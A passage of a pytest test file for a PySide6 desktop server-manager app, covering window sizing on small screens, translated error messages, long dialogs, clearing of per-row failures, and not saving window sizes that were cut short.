    window._filter.setText("no such project")

    widen_names(qtbot, window)
    window._filter.setText("")
    qtbot.wait(30)

    assert window.minimumWidth() > before


def test_a_window_the_text_size_grew_to_the_whole_screen_still_goes_back(
    qtbot, built, app_font, monkeypatch
) -> None:
    """As wide as the screen because the floor made it so, not by tiling."""
    from PySide6.QtGui import QScreen

    room = QRect(0, 0, 1000, 900)
    monkeypatch.setattr(QScreen, "availableGeometry", lambda _screen: room)
    window = geometry_window(qtbot, built, [record("a", 5005)], size=(850, 500))
    qtbot.wait(30)
    assert window.size() == QSize(850, 500)

    window.set_text_scale(200, remember=False)
    qtbot.wait(30)
    assert window.width() == room.width()
    window.set_text_scale(100, remember=False)
    qtbot.wait(30)

    assert window.size() == QSize(850, 500)


@pytest.mark.parametrize("how", ["moved", "resolution", "resolution there"])
def test_a_smaller_screen_brings_the_floor_inside_it(
    qtbot, built, monkeypatch, big_screen, how
) -> None:
    """Another screen, or this one with less room: a new resolution, or a panel."""
    from PySide6.QtGui import QScreen

    window = geometry_window(qtbot, built, [record("a", 5005)])
    qtbot.wait(30)
    small = QRect(0, 0, 600, 380)
    assert window.minimumWidth() > small.width()
    monkeypatch.setattr(QScreen, "availableGeometry", lambda _screen: small)

    if how != "resolution":
        window.windowHandle().screenChanged.emit(window.screen())
        qtbot.wait(30)
    if how == "resolution there":
        small = QRect(0, 0, 500, 320)
    if how != "moved":
        window.screen().availableGeometryChanged.emit(small)
        qtbot.wait(30)

    assert window.minimumWidth() <= small.width()
    assert window.minimumHeight() <= small.height()


# --- LWSM-1478: a core module's sentence is drawn in the user's language ------


WHY = Message("%1 is full", "the disk")
DRAWN_WHY = "«the disk is full»"


def test_a_row_s_failure_reaches_the_row_translated(qtbot, built, spoken) -> None:
    """Through the real signal, which a `str` argument would flatten."""
    window, controller = keyboard_window(qtbot, built, ["alpha"], show=True)

    with marked():
        controller.action_failed.emit(
            Path("/srv/alpha"), Message("cannot start %1: %2", "alpha", WHY)
        )
        controller.action_failed.emit(None, Message("port status is readable again"))

    error = window._rows[Path("/srv/alpha")]._error
    assert error is not None
    assert error.text() == f"«cannot start alpha: {DRAWN_WHY}»"
    assert message_of(window) == "«port status is readable again»"
    assert spoken == [error.text(), message_of(window)]


def test_a_row_draws_the_sentence_it_is_given_translated(qtbot, built) -> None:
    window, _ = keyboard_window(qtbot, built, ["alpha"])
    row = window._rows[Path("/srv/alpha")]

    with marked():
        row.show_error(WHY)

    assert row._error is not None
    assert row._error.text() == DRAWN_WHY


def test_a_hidden_row_s_failure_names_the_project_the_translation_left_out(
    qtbot, built
) -> None:
    window, _ = keyboard_window(qtbot, built, ["alpha", "beta"], show=True)
    window._filter.setText("alpha")
    beta = Path("/srv/beta")

    with marked({"cannot start %1": "it did not start"}):
        window._report_failure(beta, Message("cannot start %1", "beta"))
        assert message_of(window) == "beta: it did not start"

        window._report_failure(beta, Message("cannot stop %1", "beta"))
        assert message_of(window) == "«cannot stop beta»"


def test_what_is_known_at_start_is_drawn_translated(qtbot, built) -> None:
    with marked():
        window = MainWindow(
            build_controller(built, [], FakeProbe()), Theme.default(), [WHY, "b", "c"]
        )
        qtbot.addWidget(window)
        assert message_of(window) == f"{DRAWN_WHY} (+2 more)"

        window.show_load_error(WHY)

    assert window._load_error is not None
    assert window._load_error.text() == message_of(window) == DRAWN_WHY


@pytest.mark.parametrize(
    "error", [registry.RegistryError(WHY), registry.RegistryNotDurable(WHY)]
)
def test_why_a_list_or_a_profile_was_not_saved_is_drawn_translated(
    qtbot, built, tmp_path, monkeypatch, error: Exception
) -> None:
    window, _ = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_save=str(tmp_path / "saved.json"),
        save_raises=error,
    )

    def refuse(*_args, **_kwargs) -> None:
        raise error

    monkeypatch.setattr(registry, "export_profile", refuse)

    with marked():
        window.set_project_hidden(rows_of(window)[0]._view.path, True)
        assert message_of(window).endswith(DRAWN_WHY), message_of(window)

        window.set_status_message("")
        window._export_action.trigger()
        assert message_of(window).endswith(DRAWN_WHY), message_of(window)


def test_why_a_profile_was_refused_is_drawn_translated(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(tmp_path / "in.json")
    )

    def unreadable(_path) -> LoadResult:
        raise RegistryError(WHY)

    with marked():
        for load in (unreadable, lambda _path: LoadResult([], [WHY], 1)):
            monkeypatch.setattr(registry, "load_projects", load)
            window.set_status_message("")
            window._import_action.trigger()
            assert message_of(window) == f"Profile not loaded: {DRAWN_WHY}"


@pytest.mark.parametrize("error", [SettingsError, SettingsNotDurable])
def test_why_a_setting_was_not_saved_is_drawn_translated(qtbot, built, error) -> None:
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    def refuse(_value: int) -> None:
        raise error(WHY)

    with marked():
        window._save_setting(refuse, 1, "size", "Not saved: %1", "In doubt: %1")

    assert message_of(window) in (f"Not saved: {DRAWN_WHY}", f"In doubt: {DRAWN_WHY}")


def test_why_an_answer_was_not_kept_is_drawn_translated(
    qtbot, built, monkeypatch
) -> None:
    window, controller = trust_window(qtbot, built, lambda *_: True)
    path = Path("/srv/a")
    monkeypatch.setattr(controller, "confirm_and_start", lambda *_: WHY)
    monkeypatch.setattr(controller, "confirm_trust", lambda *_: WHY)
    monkeypatch.setattr(controller, "forget_trust", lambda _path: WHY)
    refusal = LauncherUntrusted(Path("/srv/a/s.sh"), ("./s.sh",), "f")
    monkeypatch.setattr(controller, "launcher_check", lambda _path: refusal)

    with marked():
        window._ask_to_trust(path, refusal)
        assert f"({DRAWN_WHY})" in message_of(window)

        window.set_status_message("")
        window.forget_trust(path)
        assert f"({DRAWN_WHY})" in message_of(window)

        window.set_project_start_at_login(path, True)
        error = window._rows[path]._error
        assert error is not None and f"({DRAWN_WHY})" in error.text()


def test_why_nothing_was_opened_or_stopped_is_drawn_translated(
    qtbot, built, monkeypatch
) -> None:
    from lwsm.foreign import TreeRefused

    window, controller, _asked, _stops = tree_window(
        qtbot, built, monkeypatch, [TreeRefused(WHY)], []
    )
    path = Path("/srv/theirs")
    entry = '{"kind": "open_file", "label": "Notes", "path": "n.md"}'
    controller.set_records(
        [dataclasses.replace(r, actions=(entry,)) for r in controller.records()]
    )

    def refuse(*_args) -> Path:
        raise mainwindow.project_actions.ActionRefused(WHY)

    monkeypatch.setattr(mainwindow.project_actions, "resolve_file", refuse)

    with marked():
        window._stop_project(path)
        error = window._rows[path]._error
        assert error is not None
        assert error.text() == f"cannot stop theirs: {DRAWN_WHY}"

        window.run_custom_action(path, 0)
        said = row_error(window, path)
        assert said == f"theirs: nothing was opened — {DRAWN_WHY}"


def test_why_a_theme_was_not_kept_removed_or_saved_is_drawn_translated(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    file = write_json(tmp_path / "in.json", harbour())
    seams = ThemeSeams(
        tmp_path / "themes", to_open=str(file), to_save=str(tmp_path / "out.json")
    )
    window = own_theme_window(qtbot, built, seams)

    def raises(error: Exception) -> Callable:
        def refuse(*_args, **_kwargs):
            raise error

        return refuse

    with marked():
        monkeypatch.setattr(seams.store, "save", raises(ConfigFileError(WHY)))
        window._import_theme_action.trigger()
        assert seams.failure().endswith(DRAWN_WHY)

        monkeypatch.setattr(seams.store, "save", raises(ConfigFileNotDurable(WHY)))
        assert window.add_theme(theme_of(harbour())).endswith(DRAWN_WHY)

        monkeypatch.setattr(mainwindow, "write_theme", raises(ConfigFileError(WHY)))
        window._save_theme_action.trigger()
        assert seams.failure().endswith(DRAWN_WHY)

        monkeypatch.setattr(
            mainwindow, "write_theme", raises(ConfigFileNotDurable(WHY))
        )
        window._save_theme_action.trigger()
        assert message_of(window).endswith(DRAWN_WHY)

        monkeypatch.setattr(seams.store, "remove", raises(ConfigFileError(WHY)))
        window._remove_theme("fog.json", "fog.json", Message("%1 has no name", "it"))
        assert "«it has no name»" in seams.questions[-2].lines
        assert seams.failure().endswith(DRAWN_WHY)

        monkeypatch.setattr(
            mainwindow, "read_theme", raises(themefile.ThemeRefused([WHY]))
        )
        window._import_theme_action.trigger()
        assert seams.failure().endswith(DRAWN_WHY)


def test_what_an_imported_theme_s_file_left_out_is_drawn_translated(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    file = write_json(tmp_path / "in.json", harbour())
    seams = ThemeSeams(tmp_path / "themes", to_open=str(file))
    window = own_theme_window(qtbot, built, seams)
    theme = read_theme(file)[0]
    monkeypatch.setattr(mainwindow, "read_theme", lambda _path: (theme, [WHY]))

    with marked():
        window._import_theme_action.trigger()

    assert message_of(window).endswith(DRAWN_WHY)


def test_what_the_trust_dialog_says_of_a_file_is_drawn_translated(
    qtbot, built, monkeypatch
) -> None:
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    asked: list[str] = []
    monkeypatch.setattr(
        window,
        "_ask_long_question",
        lambda _title, _heading, text, **_: asked.append(text),
    )

    with marked():
        window._confirm_dialog(
            Path("/srv/a"),
            "/usr/bin/npm",
            ("npm", "run", "dev"),
            (("dev", "vite"), (".env", Message("%1 is not shown", "it"))),
        )

    assert "dev: vite\n.env: «it is not shown»" in asked[0]


def test_a_theme_s_label_is_drawn_translated(qtbot, built, monkeypatch) -> None:
    label = Message("High contrast (%1)", "light")
    named = dataclasses.replace(THEMES[DEFAULT_THEME], label=label)
    monkeypatch.setattr(mainwindow, "THEMES", {**THEMES, DEFAULT_THEME: named})

    with marked():
        window, _ = window_for(qtbot, built, [], FakeProbe())

    assert "«High contrast (light)»" in theme_entries(window)


def test_a_theme_with_nowhere_to_go_is_refused_translated(qtbot, built) -> None:
    window, _ = window_for(qtbot, built, [], FakeProbe())

    with marked(), pytest.raises(ConfigFileError) as refused:
        window.add_theme(theme_of(harbour()))

    with marked():
        assert drawn(why(refused.value)) == "«there is no folder to keep it in»"


@pytest.mark.parametrize("sentence", [login_missed_text, stopped_text])
def test_a_list_of_names_is_joined_as_the_translator_says(qapp, sentence) -> None:
    """LWSM-1640 (14.4). Not every language lists with ", "."""
    with marked({", ": " / "}, "ProjectRow"):
        assert "alpha / beta" in sentence(("alpha", "beta"))


# --- LWSM-1669: long questions, a row's own failures, and a cut size ----------


def shown_question(monkeypatch, ask, look) -> None:
    """Show the dialog `ask` opens, hand it to `look`, and answer No."""
    from PySide6.QtWidgets import QDialog

    def answer(dialog: QDialog) -> int:
        dialog.show()
        QApplication.processEvents()
        look(dialog)
        dialog.hide()
        dialog.deleteLater()
        return QDialog.DialogCode.Rejected

    monkeypatch.setattr(mainwindow, "_answered", answer)
    ask()


LONG_QUESTIONS = {
    "stop all": lambda window: window._confirm_stop_all_dialog(
        [f"project-{n}" for n in range(30)], ["a-service"]
    ),
    "restore": lambda window: window._ask_restore_dialog(
        [f"project-{n}" for n in range(30)], True
    ),
    "login start": lambda window: window._ask_login_start_dialog(
        "a-long-project-name " * 5
    ),
    "foreign server": lambda window: window._disclose_dialog(
        Path("/srv/a"),
        types.SimpleNamespace(pid=7, exe="/usr/bin/node", cmdline="node " * 100),
    ),
    "port": lambda window: window._ask_port("a-long-project-name " * 5, "", ""),
    "socket": lambda window: window._ask_socket_path("a-long-project-name " * 5, ""),
    "health page": lambda window: window._ask_health_page("a-long-name " * 9, ""),
    "port, one word": lambda window: window._ask_port("W" * 60, "", ""),
    "socket, one word": lambda window: window._ask_socket_path("W" * 60, ""),
    "health page, one word": lambda window: window._ask_health_page("W" * 60, ""),
}


@pytest.mark.parametrize("percent", [100, 200])
@pytest.mark.parametrize("ask", LONG_QUESTIONS.values(), ids=LONG_QUESTIONS)
def test_every_question_with_a_long_text_fits_a_small_screen(
    qtbot, built, monkeypatch, app_font, ask, percent
) -> None:
    from PySide6.QtGui import QScreen
    from PySide6.QtWidgets import QLabel, QPushButton

    room = QRect(0, 0, 800, 600)
    monkeypatch.setattr(QScreen, "availableGeometry", lambda _screen: room)
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    window.set_text_scale(percent)
    seen = []

    def look(dialog) -> None:
        seen.append(dialog)
        assert dialog.width() <= room.width(), dialog.size()
        assert dialog.height() <= room.height(), dialog.size()
        for button in dialog.findChildren(QPushButton):
            if button.isVisible():
                place = QRect(button.mapTo(dialog, QPoint(0, 0)), button.size())
                assert dialog.rect().contains(place), button.text()
        for label in dialog.findChildren(QLabel):
            if label.isVisible() and label.text():
                assert label.height() >= label.heightForWidth(label.width())
                assert label.width() >= label.minimumSizeHint().width()

    shown_question(monkeypatch, lambda: ask(window), look)
    assert len(seen) == 1


@pytest.mark.parametrize("ask", ["port", "socket", "health page"])
def test_a_prompt_in_a_much_longer_language_opens_whole(
    qtbot, built, monkeypatch, app_font, ask
) -> None:
    """LWSM-1698. Qt opens a window over no more than two thirds of the screen."""
    from PySide6.QtGui import QScreen
    from PySide6.QtWidgets import QLabel, QPushButton

    monkeypatch.setattr(
        QScreen, "availableGeometry", lambda _screen: QRect(0, 0, 800, 800)
    )
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    window.set_text_scale(200)
    seen = []

    def look(dialog) -> None:
        seen.append(dialog)
        (label,) = (w for w in dialog.findChildren(QLabel) if w.text())
        assert label.height() >= label.heightForWidth(label.width())
        for button in dialog.findChildren(QPushButton):
            place = QRect(button.mapTo(dialog, QPoint(0, 0)), button.size())
            assert dialog.rect().contains(place), button.text()

    # Lines enough to pass two thirds of the screen, and to fit within it.
    with longer(lambda source: f"{source} {'and more words ' * 14}", "ProjectRow"):
        shown_question(monkeypatch, lambda: LONG_QUESTIONS[ask](window), look)
    assert len(seen) == 1


@pytest.mark.parametrize(
    ("name", "answer"),
    [
        ("stop all", False),
        ("restore", True),
        ("login start", True),
        ("foreign server", False),
    ],
)
def test_enter_in_a_long_question_gives_its_safe_answer(
    qtbot, built, monkeypatch, name, answer
) -> None:
    """Starting last session's servers is what that question is for."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    results = []

    def press_enter(dialog) -> None:
        dialog.finished.connect(results.append)
        qtbot.keyClick(dialog.focusWidget() or dialog, Qt.Key.Key_Return)

    shown_question(monkeypatch, lambda: LONG_QUESTIONS[name](window), press_enter)

    assert results == [int(answer)]


def row_error(window: MainWindow, path: Path) -> str:
    error = window._rows[path]._error
    return "" if error is None else error.text()


def test_a_failed_command_is_reported_at_its_row_until_the_next_try(
    qtbot, built
) -> None:
    """The banner is far from the row a magnifier is on. A command changes no
    state, which is what clears a row's other failures."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    path = Path("/srv/a")

    window.run_custom_action(path, 0)  # there is no such entry any more
    assert "that menu entry has changed" in row_error(window, path)
    window._report_command(path, "Refresh", ActionOutcome(exit_code=3))
    assert row_error(window, path) == "Refresh failed (exit 3)"
    assert message_of(window) == ""

    entry = '{"kind": "run_command", "label": "Refresh", "argv": ["true"]}'
    window._controller.set_records(
        [dataclasses.replace(record("a", 5005), actions=(entry,))]
    )
    window._controller.run_action = lambda *_args: True
    window.run_custom_action(path, 0)
    assert row_error(window, path) == ""
    window._report_command(path, "Refresh", ActionOutcome(exit_code=0))
    assert row_error(window, path) == ""
    assert message_of(window) == "Refresh finished"


def _refusing_then_not(controller, monkeypatch, name: str, refused: bool) -> None:
    """The controller's `name` fails once, telling why, and works after that."""
    answers = [refused]

    def ask(path: Path, *_args: object) -> bool:
        if not answers:
            return not refused
        controller.action_failed.emit(path, f"{name} was refused")
        return answers.pop()

    monkeypatch.setattr(controller, name, ask)


def test_a_command_the_controller_refused_is_forgotten_at_the_next_try(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1698. The row said that the command failed after it had worked."""
    entry = '{"kind": "run_command", "label": "Refresh", "argv": ["true"]}'
    rec = dataclasses.replace(record("a", 5005), actions=(entry,))
    window, controller = window_for(qtbot, built, [rec], FakeProbe())
    _refusing_then_not(controller, monkeypatch, "run_action", refused=False)

    window.run_custom_action(rec.path, 0)
    assert row_error(window, rec.path) == "run_action was refused"

    window.run_custom_action(rec.path, 0)
    assert row_error(window, rec.path) == ""


def test_an_open_refused_for_its_holder_is_forgotten_at_the_next_try(
    qtbot, built, monkeypatch
) -> None:
    opened: list = []
    window = opening_window(
        qtbot,
        built,
        [record("a", 5005)],
        FakeProbe(5005, holder=os.getpid()),
        opened,
        managed=[],
        disclose=lambda path, holder: True,
    )
    path = Path("/srv/a")
    controller = window._controller
    _refusing_then_not(controller, monkeypatch, "holder_changed", refused=True)

    window._open_project(path)
    assert row_error(window, path) == "holder_changed was refused"
    assert opened == []

    window._open_project(path)
    assert row_error(window, path) == ""


def test_a_failure_while_a_command_is_asked_about_is_not_the_clicks(
    qtbot, built, monkeypatch
) -> None:
    """Polls run under the question. What one of them reports stays at the row."""
    entry = '{"kind": "run_command", "label": "Refresh", "argv": ["true"]}'
    rec = dataclasses.replace(record("a", 5005), actions=(entry,))
    window, controller = window_for(qtbot, built, [rec], FakeProbe())

    def ask(path: Path, index: int) -> bool:
        controller.command_confirmation_required.emit(path, index, "fp")
        return False

    def answer(path: Path, _argv: tuple[str, ...]) -> bool:
        controller.action_failed.emit(path, "cannot start a")
        return False

    monkeypatch.setattr(controller, "run_action", ask)
    window._confirm_command = answer

    window.run_custom_action(rec.path, 0)
    window._forget_click_failure(rec.path)

    assert row_error(window, rec.path) == "cannot start a"


def test_a_command_s_yes_that_was_not_saved_is_forgotten_at_the_next_click(
    qtbot, built
) -> None:
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    path = Path("/srv/a")
    window._report_unsaved_yes(path, "disk is full")
    assert "disk is full" in row_error(window, path)

    window._forget_click_failure(path)

    assert row_error(window, path) == ""


def test_a_new_click_leaves_another_failure_of_the_row(qtbot, built) -> None:
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    path = Path("/srv/a")
    window._report_command(path, "Refresh", ActionOutcome(exit_code=3))
    window._report_failure(path, "cannot start a: the port is taken")

    window._forget_click_failure(path)

    assert row_error(window, path) == "cannot start a: the port is taken"


def test_a_size_placement_cut_is_not_saved_as_the_users(
    qtbot, built, big_screen
) -> None:
    """ADR-0007: a size a smaller screen cut short is not stored."""
    saved: list[Rect] = []

    def cut(target: Rect, **_kwargs) -> Rect:
        return dataclasses.replace(target, height=target.height - 27)

    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(0, 0),
        size=(REMEMBERED_WIDTH, 700),
        place=cut,
        save_geometry=lambda rect, *_rest: saved.append(rect),
    )
    qtbot.wait(30)
    assert window.height() == 673, "nothing was cut"

    window.close()

    assert (saved[-1].width, saved[-1].height) == (REMEMBERED_WIDTH, 700)


@pytest.mark.parametrize("opened", ["maximised", "at its size"])
def test_a_window_just_restored_is_not_taken_for_cut(
    qtbot, built, monkeypatch, opened
) -> None:
    """LWSM-1698. Restored within a moment of opening, the window got smaller, so
    the whole screen was saved as the size the user had chosen."""
    monkeypatch.setenv("XDG_SESSION_TYPE", "wayland")
    # The moment lasts however slow the machine is.
    monkeypatch.setattr(placement, "KWIN_SCRIPT_KEEP_S", 600)
    saved: list[Rect] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        size=(700, 500),
        maximized=opened == "maximised",
        place=lambda target, **_kwargs: target,
        save_geometry=lambda rect, *_rest: saved.append(rect),
    )
    if opened == "at its size":
        window.showMaximized()
    qtbot.waitUntil(lambda: window.height() > 500)

    window.showNormal()
    qtbot.waitUntil(lambda: window.height() == 500)
    window.close()

    assert (saved[-1].width, saved[-1].height) == (700, 500)


@pytest.mark.parametrize("then_the_user", [False, True])
@pytest.mark.parametrize("cut", ["as it is shown", "as it is centred"])
def test_a_size_kwin_cut_is_not_saved_as_the_users(
    qtbot, built, monkeypatch, big_screen, cut: str, then_the_user: bool
) -> None:
    """On Wayland KWin cuts a frame that does not fit, and only a resize tells of
    it. Seen on a private KWin 6.8.4: 800 came back as 772, and was saved."""
    monkeypatch.setenv("XDG_SESSION_TYPE", "wayland")
    saved: list[Rect] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        size=(REMEMBERED_WIDTH, 700),
        place=lambda target, **_kwargs: target,
        save_geometry=lambda rect, *_rest: saved.append(rect),
    )
    qtbot.wait(30)
    if cut == "as it is centred":
        window._expect_no_cut()  # the moment after it was shown has passed
        window._can_place = True
        window.centre_on_screen()

    window.resize(window.width(), 672)  # as KWin answers
    if then_the_user:
        window.resize(window.width(), 650)
    window.close()

    assert saved[-1].height == (650 if then_the_user else 700)
